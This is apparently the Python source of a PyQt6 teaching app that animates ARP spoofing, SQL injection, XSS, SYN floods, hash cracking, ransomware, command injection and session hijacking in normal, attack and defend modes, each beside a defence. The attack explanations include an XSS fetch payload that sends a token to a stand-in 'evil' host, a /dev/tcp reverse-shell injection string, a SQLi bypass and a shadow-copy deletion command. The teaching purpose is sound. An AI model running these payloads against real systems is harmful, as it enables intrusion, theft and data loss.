import ctypes
import hashlib
import html
import io
import math
import os
import random
import re
import secrets
import sys
import time
import webbrowser
from dataclasses import dataclass, field
from pathlib import Path

# Guard stdout/stderr for PyInstaller --windowed (--noconsole) builds
if sys.stdout is None:
    sys.stdout = io.StringIO()
if sys.stderr is None:
    sys.stderr = io.StringIO()

if os.name == "nt":
    from ctypes import wintypes

from PyQt6.QtCore import (
    QPointF,
    QRectF,
    Qt,
    QTimer,
)
from PyQt6.QtGui import (
    QBrush,
    QColor,
    QFont,
    QIcon,
    QLinearGradient,
    QPainter,
    QPainterPath,
    QPen,
    QPixmap,
    QPolygonF,
    QRadialGradient,
)
from PyQt6.QtWidgets import (
    QApplication,
    QButtonGroup,
    QComboBox,
    QFileDialog,
    QFrame,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QMainWindow,
    QMessageBox,
    QPushButton,
    QRadioButton,
    QSizePolicy,
    QSlider,
    QStackedWidget,
    QTabWidget,
    QTextBrowser,
    QVBoxLayout,
    QWidget,
)

# =====================================================================
# BRANDING & TACTICAL HACKER PALETTE
# =====================================================================
APP_TITLE = "SpecterGrid: Cyber Range - Done By RA"
APP_SUBTITLE = "Interactive Ethical Hacking, Normal-to-Attack Visualizer & CEH Defense Studio"
APP_ID = "ra.spectergrid.cyberrange.2.0"
COFFEE_URL = "https://www.paypal.com/ncp/payment/VT3V6ALUF2UQA"

COL_BG_DEEP = "#05090F"
COL_BG_CARD = "#0A111B"
COL_BG_PANEL = "#0D1724"
COL_BORDER = "#1A2B42"
COL_EMERALD = "#00F5A0"
COL_CYAN = "#00D9FF"
COL_CRIMSON = "#FF2E63"
COL_AMBER = "#FFB800"
COL_DORMANT = "#36495E"
COL_TEXT = "#E6F1FF"
COL_MUTED = "#7B93B0"

IPV4_STRICT_RE = re.compile(r"^(?:\d{1,3}\.){3}\d{1,3}$")


def resource_path(filename: str) -> Path:
    """Resolve bundled PyInstaller (--onefile) or local directory assets."""
    candidates = []
    if hasattr(sys, "_MEIPASS"):
        candidates.append(Path(sys._MEIPASS) / filename)
    if getattr(sys, "frozen", False):
        candidates.append(Path(sys.executable).resolve().parent / filename)
    candidates.append(Path(__file__).resolve().parent / filename)
    candidates.append(Path.cwd() / filename)
    for p in candidates:
        if p.exists():
            return p
    return candidates[0]


def enable_windows_dark_titlebar(hwnd: int) -> None:
    """Force native dark Windows 10/11 titlebar via DWM API."""
    if os.name != "nt":
        return
    try:
        dwmapi = ctypes.windll.dwmapi
        val = ctypes.c_int(1)
        res = dwmapi.DwmSetWindowAttribute(
            wintypes.HWND(hwnd), 20, ctypes.byref(val), ctypes.sizeof(val)
        )
        if res != 0:
            dwmapi.DwmSetWindowAttribute(
                wintypes.HWND(hwnd), 19, ctypes.byref(val), ctypes.sizeof(val)
            )
    except Exception:
        pass


def generate_fallback_cyber_pixmap(size: int = 256) -> QPixmap:
    """Renders a neon emerald/cyan cyber-shield reticle emblem if logo files are absent."""
    pix = QPixmap(size, size)
    pix.fill(Qt.GlobalColor.transparent)
    p = QPainter(pix)
    p.setRenderHint(QPainter.RenderHint.Antialiasing)

    rect = QRectF(4, 4, size - 8, size - 8)
    bg = QLinearGradient(0, 0, size, size)
    bg.setColorAt(0.0, QColor("#07101B"))
    bg.setColorAt(0.5, QColor("#0D1F33"))
    bg.setColorAt(1.0, QColor("#04080E"))

    clip = QPainterPath()
    clip.addRoundedRect(rect, size * 0.22, size * 0.22)
    p.fillPath(clip, QBrush(bg))

    aura = QRadialGradient(size * 0.5, size * 0.5, size * 0.44)
    aura.setColorAt(0.0, QColor(0, 245, 160, 180))
    aura.setColorAt(0.55, QColor(0, 217, 255, 75))
    aura.setColorAt(1.0, QColor(5, 9, 15, 0))
    p.setPen(Qt.PenStyle.NoPen)
    p.setBrush(QBrush(aura))
    p.drawEllipse(QPointF(size * 0.5, size * 0.5), size * 0.42, size * 0.42)

    cx, cy = size * 0.5, size * 0.5
    s = size * 0.29
    shield = QPolygonF(
        [
            QPointF(cx, cy - s),
            QPointF(cx + s * 0.88, cy - s * 0.50),
            QPointF(cx + s * 0.72, cy + s * 0.38),
            QPointF(cx, cy + s * 1.05),
            QPointF(cx - s * 0.72, cy + s * 0.38),
            QPointF(cx - s * 0.88, cy - s * 0.50),
        ]
    )
    p.setPen(QPen(QColor(COL_EMERALD), max(2.2, size * 0.035)))
    p.setBrush(QColor(7, 17, 28, 205))
    p.drawPolygon(shield)

    p.setPen(QPen(QColor(COL_CYAN), max(1.6, size * 0.022)))
    p.setBrush(Qt.BrushStyle.NoBrush)
    p.drawEllipse(QPointF(cx, cy - s * 0.03), s * 0.36, s * 0.36)
    p.drawLine(QPointF(cx - s * 0.52, cy - s * 0.03), QPointF(cx + s * 0.52, cy - s * 0.03))
    p.drawLine(QPointF(cx, cy - s * 0.55), QPointF(cx, cy + s * 0.48))

    p.setPen(QPen(QColor(COL_EMERALD), max(2.0, size * 0.028)))
    p.drawRoundedRect(rect, size * 0.22, size * 0.22)
    p.end()
    return pix


def build_app_icon() -> QIcon:
    """Combines logo.ico and logo.png across all Windows DPI sizes."""
    ico_path = resource_path("logo.ico")
    png_path = resource_path("logo.png")
    icon = QIcon()

    if ico_path.exists():
        icon = QIcon(str(ico_path))

    if png_path.exists():
        pix = QPixmap(str(png_path))
        if not pix.isNull():
            for sz in (16, 24, 32, 48, 64, 128, 256):
                icon.addPixmap(
                    pix.scaled(
                        sz,
                        sz,
                        Qt.AspectRatioMode.KeepAspectRatio,
                        Qt.TransformationMode.SmoothTransformation,
                    )
                )

    if icon.isNull():
        fb = generate_fallback_cyber_pixmap(256)
        for sz in (16, 24, 32, 48, 64, 128, 256):
            icon.addPixmap(
                fb.scaled(
                    sz,
                    sz,
                    Qt.AspectRatioMode.KeepAspectRatio,
                    Qt.TransformationMode.SmoothTransformation,
                )
            )
    return icon


def load_rounded_logo(size: int = 50, radius: int = 11) -> QPixmap:
    """Loads logo.png (or logo.ico fallback) with high-DPI smooth rounded corners."""
    dpr = 2.0
    target = int(size * dpr)
    rad = radius * dpr

    png_path = resource_path("logo.png")
    ico_path = resource_path("logo.ico")
    raw = QPixmap()

    if png_path.exists():
        raw = QPixmap(str(png_path))
    if raw.isNull() and ico_path.exists():
        raw = QIcon(str(ico_path)).pixmap(target, target)
    if raw.isNull():
        raw = generate_fallback_cyber_pixmap(target)

    scaled = raw.scaled(
        target,
        target,
        Qt.AspectRatioMode.KeepAspectRatioByExpanding,
        Qt.TransformationMode.SmoothTransformation,
    )
    x = max(0, (scaled.width() - target) // 2)
    y = max(0, (scaled.height() - target) // 2)
    cropped = scaled.copy(x, y, target, target)

    out = QPixmap(target, target)
    out.fill(Qt.GlobalColor.transparent)
    p = QPainter(out)
    p.setRenderHint(QPainter.RenderHint.Antialiasing)
    p.setRenderHint(QPainter.RenderHint.SmoothPixmapTransform)
    path = QPainterPath()
    path.addRoundedRect(QRectF(0, 0, target, target), rad, rad)
    p.setClipPath(path)
    p.drawPixmap(0, 0, cropped)
    p.end()

    out.setDevicePixelRatio(dpr)
    return out


def build_wireshark_hex_frame(proto_header: str, payload: str) -> str:
    """Generates an authentic Wireshark-style Hex + ASCII frame dump."""
    raw = f"{proto_header} | {payload}".encode("utf-8", errors="replace")[:48]
    lines = []
    for offset in range(0, len(raw), 16):
        chunk = raw[offset : offset + 16]
        hex_part = " ".join(f"{b:02x}" for b in chunk).ljust(47)
        ascii_part = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        lines.append(f"  0x{offset:04x}  {hex_part}  |{ascii_part}|")
    return "\n".join(lines)


# =====================================================================
# 8 CEH MODULES (WITH NORMAL, ATTACK & DEFEND FLOWS) + 16 QUIZ QUESTIONS
# =====================================================================
MODULES_DATA = [
    {
        "id": "mitm",
        "num": "01",
        "name": "ARP Spoofing & MITM",
        "tag": "LAN Wiretap • T1557.002",
        "mitre": "MITRE T1557.002",
        "cwe": "CWE-300: MITM Channel",
        "osi": "Layer 2 (ARP) → Layer 7",
        "summary_normal": "Normal LAN: Victim resolves the real Switch MAC (00:1A:2B:00:00:01) and communicates directly with the Portal.",
        "summary_attack": "Attacker Mode: Rogue host sends fake ARP replies so Victim routes traffic through the Attacker's packet sniffer!",
        "summary_defend": "Defending Mode: Switch Dynamic ARP Inspection (DAI) drops forged ARP packets & TLS 1.3 encrypts all traffic.",
        "nodes": [
            {
                "id": "victim",
                "label": "Employee Laptop",
                "sub": "192.168.1.10",
                "kind": "laptop",
                "role": "system",
                "x": 0.15,
                "y": 0.38,
                "mac": "MAC: AA:BB:CC:10:20:30",
                "ports": "TCP Client",
                "info": "Workstation communicating on the local subnet via its ARP cache.",
            },
            {
                "id": "switch",
                "label": "LAN Switch / GW",
                "sub": "192.168.1.1",
                "kind": "router",
                "role": "defense",
                "x": 0.50,
                "y": 0.26,
                "mac": "MAC: 00:1A:2B:00:00:01",
                "ports": "VLAN 10 / DAI Engine",
                "info": "Routes traffic out to the server. Enforces Dynamic ARP Inspection in Defending Mode.",
            },
            {
                "id": "server",
                "label": "Login Portal",
                "sub": "203.0.113.50",
                "kind": "server",
                "role": "system",
                "x": 0.85,
                "y": 0.38,
                "mac": "MAC: 00:50:56:99:88:77",
                "ports": "HTTP :80 / HTTPS :443",
                "info": "Destination web portal authenticating employee logins.",
            },
            {
                "id": "attacker",
                "label": "Rogue Sniffer",
                "sub": "192.168.1.66",
                "kind": "attacker",
                "role": "threat",
                "x": 0.50,
                "y": 0.68,
                "mac": "MAC: DE:AD:BE:EF:13:37",
                "ports": "ARP Spoofer + Wiretap",
                "info": "Idle during Normal Mode. Broadcasts forged Gratuitous ARP replies in Attacker Mode.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>01 // ARP Spoofing &amp; Man-in-the-Middle (MITM)</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> Your laptop asks the LAN <i>"Who has 192.168.1.1?"</i> via ARP, stores the router's real MAC address (<code>00:1A:2B:00:00:01</code>), and sends frames straight through the switch.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> Standard ARP has zero verification. In <b>Attacker Mode</b>, a rogue PC on the same Wi-Fi/LAN sends fake ARP replies claiming <i>"192.168.1.1 is at MY MAC (DE:AD:BE:EF:13:37)"</i>. Your laptop updates its ARP table and hands every packet directly to the attacker!</p>
        <pre style='background:#05090F; color:#FF99B0; padding:8px; border:1px solid #3D1626;'>
# Forged ARP Reply poisons the Victim's cache:
192.168.1.1 is-at DE:AD:BE:EF:13:37
# Any unencrypted HTTP login is read straight off the wire:
POST /login --&gt; USER=admin_corp &amp; PASS=S3cr3t_V4ult!</pre>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It:</b></p>
        <pre style='background:#05090F; color:#8CEBFF; padding:8px; border:1px solid #123B4F;'>
! 1. Switch Dynamic ARP Inspection (DAI) drops spoofed MAC-to-IP claims:
ip dhcp snooping vlan 10
ip arp inspection vlan 10
! 2. HTTPS (TLS 1.3 + HSTS) encrypts payloads even on untrusted public Wi-Fi.</pre>
        """,
    },
    {
        "id": "sqli",
        "num": "02",
        "name": "SQL Injection (SQLi)",
        "tag": "Database Bypass • T1190",
        "mitre": "MITRE T1190",
        "cwe": "CWE-89: SQL Injection",
        "osi": "Layer 7 (Web App → SQL DB)",
        "summary_normal": "Normal Login: Employee 'jdoe' enters credentials; database checks matching row and logs in 1 standard user.",
        "summary_attack": "Attacker Mode: Injecting `' OR '1'='1' --` rewrites the SQL query logic to ALWAYS TRUE, dumping secret admin accounts!",
        "summary_defend": "Defending Mode: Prepared Statements lock the SQL structure first and treat `' OR '1'='1'` as harmless plain text.",
        "nodes": [
            {
                "id": "client",
                "label": "Login Client",
                "sub": "Browser Form",
                "kind": "laptop",
                "role": "dual",
                "x": 0.14,
                "y": 0.40,
                "mac": "POST /api/login",
                "ports": "Username & Password",
                "info": "Submits login form. Sends normal credentials in Normal Mode, or SQL payloads in Attacker Mode.",
            },
            {
                "id": "webapp",
                "label": "Web App Server",
                "sub": "Auth Backend",
                "kind": "server",
                "role": "system",
                "x": 0.39,
                "y": 0.40,
                "mac": "app.corp.internal",
                "ports": "TCP 443 → 5432",
                "info": "Sends user credentials to the SQL database engine.",
            },
            {
                "id": "parser",
                "label": "SQL Query Parser",
                "sub": "AST Engine",
                "kind": "router",
                "role": "defense",
                "x": 0.64,
                "y": 0.40,
                "mac": "PostgreSQL Engine",
                "ports": "Prepared Statements",
                "info": "Compiles SQL syntax. Parameterized binding prevents input from becoming executable SQL code.",
            },
            {
                "id": "db",
                "label": "Users Database",
                "sub": "4,820 Account Rows",
                "kind": "database",
                "role": "system",
                "x": 0.87,
                "y": 0.40,
                "mac": "vault-db.internal",
                "ports": "TCP 5432",
                "info": "Holds user accounts, admin roles, and password hashes.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>02 // SQL Injection (Authentication Bypass &amp; Data Dump)</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> A user enters <code>jdoe</code> and their password; the database checks for an exact match and returns that single user profile.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> When an app glues raw user text directly into a SQL string, typing a single quote <code>'</code> closes the text field early and lets the attacker inject new SQL commands:</p>
        <pre style='background:#05090F; color:#FF99B0; padding:8px; border:1px solid #3D1626;'>
# Vulnerable string concatenation:
sql = f"SELECT * FROM users WHERE user = '{user}' AND pass = '{pw}'"
# Attacker enters:  ' OR '1'='1' --
# Database runs:    SELECT * FROM users WHERE user = '' OR '1'='1' --'
# Because '1'='1' is ALWAYS TRUE, the database unlocks the first row (Admin)!</pre>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It (Parameterized Queries):</b></p>
        <pre style='background:#05090F; color:#8CEBFF; padding:8px; border:1px solid #123B4F;'>
# Patched Prepared Statement compiles SQL grammar BEFORE inserting data:
cursor.execute("SELECT * FROM users WHERE user = %s AND pass = %s", (user, pw))
# Database literally searches for a username named "' OR '1'='1' --" -&gt; 0 matches!</pre>
        """,
    },
    {
        "id": "xss",
        "num": "03",
        "name": "Stored XSS Attack",
        "tag": "Browser Script • T1059.007",
        "mitre": "MITRE T1059.007",
        "cwe": "CWE-79: Stored XSS",
        "osi": "Layer 7 (HTML DOM & JS)",
        "summary_normal": "Normal Forum: Users post plain text comments that are stored in the DB and displayed safely to readers.",
        "summary_attack": "Attacker Mode: Malicious `<script>` saved in a forum post executes silently inside every visitor's browser!",
        "summary_defend": "Defending Mode: HTML Escaping (`&lt;script&gt;`) + Content-Security-Policy (CSP) render the payload as harmless text.",
        "nodes": [
            {
                "id": "poster",
                "label": "Forum Poster",
                "sub": "Submits Comment",
                "kind": "laptop",
                "role": "dual",
                "x": 0.15,
                "y": 0.32,
                "mac": "POST /forum/comment",
                "ports": "Comment Author",
                "info": "Posts normal comments in Normal Mode, or embeds hidden <script> tags in Attacker Mode.",
            },
            {
                "id": "db",
                "label": "Forum Web & DB",
                "sub": "Stores Thread",
                "kind": "database",
                "role": "defense",
                "x": 0.50,
                "y": 0.28,
                "mac": "forum.corp.com",
                "ports": "HTML Renderer + CSP",
                "info": "Stores comments and serves the thread HTML to all visitors.",
            },
            {
                "id": "victim",
                "label": "Visitor Browser",
                "sub": "DOM Engine",
                "kind": "laptop",
                "role": "system",
                "x": 0.85,
                "y": 0.34,
                "mac": "Trusted Origin DOM",
                "ports": "JavaScript V8",
                "info": "Loads the forum page. Runs embedded scripts unless sanitized and protected by CSP.",
            },
            {
                "id": "c2",
                "label": "Attacker Drop Server",
                "sub": "c2-drop.evil:8443",
                "kind": "attacker",
                "role": "threat",
                "x": 0.52,
                "y": 0.68,
                "mac": "Data Exfil Listener",
                "ports": "TCP :8443",
                "info": "Offline in Normal Mode. Receives stolen browser data triggered by injected XSS scripts.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>03 // Stored Cross-Site Scripting (XSS)</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> A community board saves user comments in a database and renders them as readable text for everyone viewing the thread.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> If the site inserts raw comment strings into the page via <code>innerHTML</code> without escaping HTML tags, an attacker can post a <code>&lt;script&gt;</code> block. Every visitor's browser thinks the script came from the trusted website itself and runs it!</p>
        <pre style='background:#05090F; color:#FF99B0; padding:8px; border:1px solid #3D1626;'>
// Vulnerable rendering executes attacker JavaScript in every reader's browser:
commentDiv.innerHTML = postFromDB;
// Payload: &lt;script&gt;fetch('https://c2-drop.evil:8443/log?d=' + localStorage.token)&lt;/script&gt;</pre>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It:</b></p>
        <pre style='background:#05090F; color:#8CEBFF; padding:8px; border:1px solid #123B4F;'>
// 1. Escape HTML entities / render via safe textContent:
commentDiv.textContent = postFromDB;   // Shows literal "&lt;script&gt;..." text safely
// 2. Enforce strict Content-Security-Policy header:
Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self'</pre>
        """,
    },
    {
        "id": "ddos",
        "num": "04",
        "name": "DDoS TCP SYN Flood",
        "tag": "Queue Exhaustion • T1498",
        "mitre": "MITRE T1498.001",
        "cwe": "CWE-400: Resource Exhaustion",
        "osi": "Layer 4 (TCP Handshake)",
        "summary_normal": "Normal Traffic: Customers complete the 3-way TCP handshake (SYN → SYN-ACK → ACK) in 12ms with plenty of free server slots.",
        "summary_attack": "Attacker Mode: Botnet floods fake SYN packets that never finish the handshake, jamming all 32 server slots (503 Offline)!",
        "summary_defend": "Defending Mode: Stateless SYN Cookies & Edge Scrubbing filter fake SYNs with 0 RAM wasted—real customers stay online.",
        "nodes": [
            {
                "id": "bot1",
                "label": "Botnet Swarm A",
                "sub": "14k IoT Devices",
                "kind": "botnet",
                "role": "threat",
                "x": 0.14,
                "y": 0.22,
                "mac": "Spoofed Source IPs",
                "ports": "Raw SYN Flooder",
                "info": "Dormant in Normal Mode. Floods spoofed TCP SYN packets during Attacker Mode.",
            },
            {
                "id": "bot2",
                "label": "Botnet Swarm B",
                "sub": "20k Routers",
                "kind": "botnet",
                "role": "threat",
                "x": 0.14,
                "y": 0.45,
                "mac": "Spoofed Source IPs",
                "ports": "Raw SYN Flooder",
                "info": "Secondary zombie cluster overwhelming server connection queues.",
            },
            {
                "id": "legit",
                "label": "Real Customers",
                "sub": "Normal Web Traffic",
                "kind": "laptop",
                "role": "system",
                "x": 0.14,
                "y": 0.70,
                "mac": "Full 3-Way Handshake",
                "ports": "HTTPS :443",
                "info": "Everyday visitors completing valid SYN -> SYN/ACK -> ACK handshakes.",
            },
            {
                "id": "waf",
                "label": "Edge Gateway / LB",
                "sub": "Traffic Scrubber",
                "kind": "router",
                "role": "defense",
                "x": 0.48,
                "y": 0.44,
                "mac": "Anycast Edge VIP",
                "ports": "Stateless SYN Cookies",
                "info": "Validates TCP handshakes before allocating server memory in Defending Mode.",
            },
            {
                "id": "server",
                "label": "App Origin Server",
                "sub": "32-Slot TCP Queue",
                "kind": "server",
                "role": "system",
                "x": 0.82,
                "y": 0.44,
                "mac": "prod-web-01",
                "ports": "TCP :443 Listener",
                "info": "Holds open connection slots. Crashes to 503 if half-open SYN_RECV slots hit 32/32.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>04 // DDoS Botnet TCP SYN Flood</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> Every TCP connection performs a polite 3-step handshake: Client sends <code>SYN</code> → Server replies <code>SYN-ACK</code> → Client confirms with <code>ACK</code>, establishing a fast session.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> A botnet blasts thousands of <code>SYN</code> packets using fake, unreachable return IP addresses. The server replies <code>SYN-ACK</code> to nobody and holds its 32 memory slots open waiting in <code>SYN_RECV</code>—locking real customers out with <code>503 Service Unavailable</code>!</p>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It (TCP SYN Cookies):</b></p>
        <pre style='background:#05090F; color:#8CEBFF; padding:8px; border:1px solid #123B4F;'>
# Kernel encodes handshake state inside a cryptographic sequence number (0 RAM used!)
sysctl -w net.ipv4.tcp_syncookies=1
# Fake bot IPs never reply with a valid ACK, so they consume zero server queue slots.</pre>
        """,
    },
    {
        "id": "crack",
        "num": "05",
        "name": "Password & Hash Vault",
        "tag": "GPU Cracking • T1110.002",
        "mitre": "MITRE T1110.002",
        "cwe": "CWE-916: Weak Hash Effort",
        "osi": "Cryptographic Credential Storage",
        "summary_normal": "Normal Auth Vault: System hashes your password one-way upon login to verify identity without storing plaintext.",
        "summary_attack": "Attacker Mode: Database hashes leaked! 8x GPU rig blasts 160 Billion MD5/sec & Rainbow Tables to crack weak hashes.",
        "summary_defend": "Defending Mode: Unique 128-bit Salt + Memory-Hard Argon2id (64MB RAM/hash) starve GPUs down to 1,800 H/s—uncrackable!",
        "nodes": [],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>05 // Password Hashing, GPU Cracking &amp; Salting</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> Websites never need to store your real password—they run it through a one-way cryptographic hash function and compare the resulting digest when you log in.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> If a database is breached and used fast, unsalted hashes like <b>MD5</b> or raw <b>SHA-256</b>, an attacker's GPU rig tests <b>55 to 160 Billion guesses per second</b>—or matches common passwords in 0.0001s using precomputed <b>Rainbow Tables</b>.</p>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It (CSPRNG Salt + Argon2id):</b></p>
        <pre style='background:#05090F; color:#8CEBFF; padding:8px; border:1px solid #123B4F;'>
# 1. Unique random 128-bit Salt per user destroys all Rainbow Tables
salt = secrets.token_bytes(16)
# 2. Argon2id requires 64 MB of RAM per single guess, throttling GPUs by 99.9999%!</pre>
        """,
    },
    {
        "id": "ransom",
        "num": "06",
        "name": "Ransomware Kill Chain",
        "tag": "Phish → Encrypt • T1486",
        "mitre": "MITRE T1566 → T1486",
        "cwe": "Endpoint & SMB Encryption Chain",
        "osi": "Email → Process Tree → File Shares",
        "summary_normal": "Normal Office Workflow: Clean vendor PDFs arrive by email while staff read/write healthy spreadsheets on Corporate NAS.",
        "summary_attack": "Attacker Mode: Trojanned `.docm` macro spawns PowerShell, fetches RSA-4096 key, wipes Shadow Copies & locks SMB shares!",
        "summary_defend": "Defending Mode: EDR kills `WINWORD → PowerShell` instantly, while Immutable WORM Backups keep 100% of files recoverable.",
        "nodes": [
            {
                "id": "mail",
                "label": "Email Gateway",
                "sub": "Inbound Attachments",
                "kind": "router",
                "role": "dual",
                "x": 0.14,
                "y": 0.36,
                "mac": "SMTP Mail Relay",
                "ports": "Normal PDF vs Phish .docm",
                "info": "Delivers legitimate vendor PDFs in Normal Mode, or weaponized macro attachments in Attacker Mode.",
            },
            {
                "id": "endpoint",
                "label": "Finance PC-04",
                "sub": "Office Workstation",
                "kind": "laptop",
                "role": "defense",
                "x": 0.42,
                "y": 0.38,
                "mac": "10.20.4.18 (EDR Sensor)",
                "ports": "ASR & Process Guard",
                "info": "Employee workstation. EDR blocks Office from spawning hidden PowerShell processes in Defending Mode.",
            },
            {
                "id": "c2",
                "label": "Ransomware C2",
                "sub": "RSA-4096 Key Drop",
                "kind": "attacker",
                "role": "threat",
                "x": 0.64,
                "y": 0.22,
                "mac": "Hidden Onion C2",
                "ports": "Key Exchange",
                "info": "Offline in Normal Mode. Supplies asymmetric encryption key during ransomware detonation.",
            },
            {
                "id": "fileserver",
                "label": "Corp File Vault",
                "sub": "\\\\CORP-NAS\\Shares",
                "kind": "database",
                "role": "system",
                "x": 0.86,
                "y": 0.38,
                "mac": "SMB Port 445 + WORM",
                "ports": "Business Datasets",
                "info": "Shared company files. Backed by Immutable WORM snapshots in Defending Mode.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>06 // Phishing-to-Ransomware Kill Chain</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> Finance staff receive standard PDF invoices and save daily reports to shared network folders backed by automatic snapshots.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> A spear-phishing Word macro silently launches <code>powershell.exe</code>, pulls an RSA-4096 public key from C2, runs <code>vssadmin delete shadows /all</code> to destroy local backups, and encrypts shared drives with AES-256.</p>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It:</b></p>
        <ul style='color:#C6D7EB;'>
            <li><b>Attack Surface Reduction (ASR) &amp; EDR:</b> Immediately blocks Word/Excel from spawning <code>powershell.exe</code> or <code>cmd.exe</code>.</li>
            <li><b>Immutable WORM Backups (3-2-1-1-0):</b> Write-Once-Read-Many offline snapshots cannot be deleted or encrypted even by compromised admin accounts.</li>
        </ul>
        """,
    },
    {
        "id": "cmdi",
        "num": "07",
        "name": "OS Command Injection",
        "tag": "Reverse Shell • T1059.004",
        "mitre": "MITRE T1059.004",
        "cwe": "CWE-78: OS Command Injection",
        "osi": "Layer 7 → OS `/bin/sh` → TCP :4444",
        "summary_normal": "Normal Diagnostic Tool: Admin types `8.8.8.8` into web ping utility; server runs 1 ICMP ping and returns `11.8ms`.",
        "summary_attack": "Attacker Mode: Appending `; bash -i >& /dev/tcp/...` tricks `/bin/sh` into dialing a full Reverse Shell out to `:4444`!",
        "summary_defend": "Defending Mode: `shell=False` argument array + strict IPv4 check + Egress Firewall block subshells and outbound callbacks.",
        "nodes": [
            {
                "id": "operator",
                "label": "Tool User / Attacker",
                "sub": "Web Input + :4444",
                "kind": "laptop",
                "role": "dual",
                "x": 0.15,
                "y": 0.34,
                "mac": "GET /api/ping?ip=...",
                "ports": "Admin vs Listener :4444",
                "info": "Sends clean IP 8.8.8.8 in Normal Mode, or appends `;` shell commands + reverse listener in Attacker Mode.",
            },
            {
                "id": "webtool",
                "label": "NetDiag Web App",
                "sub": "Ping Endpoint",
                "kind": "server",
                "role": "defense",
                "x": 0.48,
                "y": 0.30,
                "mac": "netdiag.corp.internal",
                "ports": "IPv4 Validator",
                "info": "Backend web utility calling the operating system's ping binary.",
            },
            {
                "id": "shell",
                "label": "Server OS Process",
                "sub": "ping / /bin/sh",
                "kind": "router",
                "role": "system",
                "x": 0.83,
                "y": 0.34,
                "mac": "Linux App Host",
                "ports": "execve vs /bin/sh -c",
                "info": "Runs clean execve(ping) when safe, or spawns /bin/sh subshell if vulnerable os.system() is used.",
            },
            {
                "id": "egress",
                "label": "Outbound Firewall",
                "sub": "Egress Port :4444",
                "kind": "database",
                "role": "defense",
                "x": 0.50,
                "y": 0.68,
                "mac": "Perimeter NGFW",
                "ports": "Default-Deny Egress",
                "info": "Blocks unauthorized outbound reverse-shell callbacks from internal servers in Defending Mode.",
            },
        ],
        "xray_html": """
        <h3 style='color:#00F5A0; margin-bottom:4px;'>07 // OS Command Injection &amp; Outbound Reverse Shells</h3>
        <p style='color:#C2D4E8;'><b>🟢 How It Normally Works:</b> An internal web dashboard lets IT staff enter an IP like <code>8.8.8.8</code> to test network reachability via <code>ping</code>.</p>
        <p style='color:#FF99B0;'><b>🔴 How the Attack Happens:</b> If the backend runs <code>os.system("ping -c 1 " + ip)</code>, Linux hands the string to <code>/bin/sh</code>. Adding a semicolon <code>;</code> chains a brand-new OS command that dials an interactive shell out through the firewall:</p>
        <pre style='background:#05090F; color:#FF99B0; padding:8px; border:1px solid #3D1626;'>
# Input: 8.8.8.8; bash -i &gt;&amp; /dev/tcp/10.10.14.5/4444 0&gt;&amp;1
# Server executes ping, then hands the attacker live command-line control!</pre>
        <p style='color:#8CEBFF;'><b>🛡️ How Defending Mode Stops It:</b></p>
        <pre style='background:#05090F; color:#8CEBFF; padding:8px; border:1px solid #123B4F;'>
ipaddress.IPv4Address(user_ip)  # Rejects any string containing ';', '&amp;&amp;', '|'
subprocess.run(["/bin/ping", "-c", "1", user_ip], shell=False)  # Zero shell spawned!</pre>
        """,
    },
    {
        "id": "hijack",
        "num": "08",
        "name": "Session Hijacking",
        "tag": "Token Replay • T1550.004",
        "mitre": "MITRE T1550.004 / T1539",
        "cwe": "CWE-384: Session Hijacking",
        "osi": "Layer 7 (HTTP Session & JWT State)",
        "summary_normal": "Normal Session: Employee logs in once with MFA, gets token `SID=9F82A1`, and makes authorized API calls from `192.168.1.10`.",
        "summary_attack": "Attacker Mode: Hijacker replays stolen/fixated token `SID=9F82A1` from foreign IP `185.220.101.42`—bypassing password & MFA!",
        "summary_defend": "Defending Mode: Device/TLS Token Binding (DPoP) + Impossible-Travel IP check revoke the replayed token (`401 REVOKED`)!",
        "nodes": [
            {
                "id": "user",
                "label": "Logged-In User",
                "sub": "192.168.1.10 (Trusted)",
                "kind": "laptop",
                "role": "system",
                "x": 0.15,
                "y": 0.32,
                "mac": "Token: SID=9F82A1",
                "ports": "MFA Verified Device",
                "info": "Legitimate employee holding an active authenticated session cookie/JWT.",
            },
            {
                "id": "session_gw",
                "label": "Session Auth Engine",
                "sub": "Token Validator",
                "kind": "router",
                "role": "defense",
                "x": 0.52,
                "y": 0.32,
                "mac": "auth.corp-bank.com",
                "ports": "DPoP & Token Binding",
                "info": "Checks session cookies/JWTs. Enforces device cryptographic binding & anomaly detection in Defending Mode.",
            },
            {
                "id": "vault_api",
                "label": "Treasury Wire API",
                "sub": "/api/wire-transfer",
                "kind": "database",
                "role": "system",
                "x": 0.86,
                "y": 0.36,
                "mac": "core-ledger.internal",
                "ports": "Privileged Actions",
                "info": "Executes high-value account actions for valid authenticated sessions.",
            },
            {
                "id": "hijacker",
                "label": "Session Hijacker",
